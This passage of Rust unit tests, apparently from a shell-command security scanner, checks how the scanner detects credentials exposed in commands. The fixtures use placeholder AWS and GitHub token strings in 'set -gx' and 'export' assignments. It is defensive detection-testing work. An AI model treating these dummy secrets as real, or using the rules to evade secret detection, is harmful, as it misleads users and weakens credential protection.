        // Canonical fish form: `set -gx VAR value` (space, no `=`).
        let input = "set -gx AWS_ACCESS_KEY_ID AKIAIOSFODNN7EXAMPLE";
        let findings = check(input, ShellType::Fish, ScanContext::Exec);
        assert!(
            findings.is_empty(),
            "fish set -gx VAR value should be suppressed: {findings:?}"
        );
    }

    #[test]
    fn command_omissions_keep_the_provider_finding() {
        use crate::rules::command;

        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let assignment = format!("GITHUB_TOKEN=ghp_{}", "0".repeat(36));
        let long = "x".repeat(command::MAX_COMMAND_NORMALIZED_TOKEN_BYTES + 1);
        let oversized = format!("env {assignment} printf {long}; export {assignment}");
        let findings = check_known_patterns(&oversized, ShellType::Posix, ScanContext::Exec);
        assert!(matches!(findings.as_slice(), [f] if f.rule_id == RuleId::CredentialInText));

        let _scope = crate::extract::ScanWorkScope::enter_with(0);
        let input = format!("export {assignment}");
        let findings = command::check(&input, ShellType::Posix, None, ScanContext::Exec);
        assert!(findings.is_empty());
        let findings = check_known_patterns(&input, ShellType::Posix, ScanContext::Exec);
        assert!(matches!(findings.as_slice(), [f] if f.rule_id == RuleId::CredentialInText));
    }
}
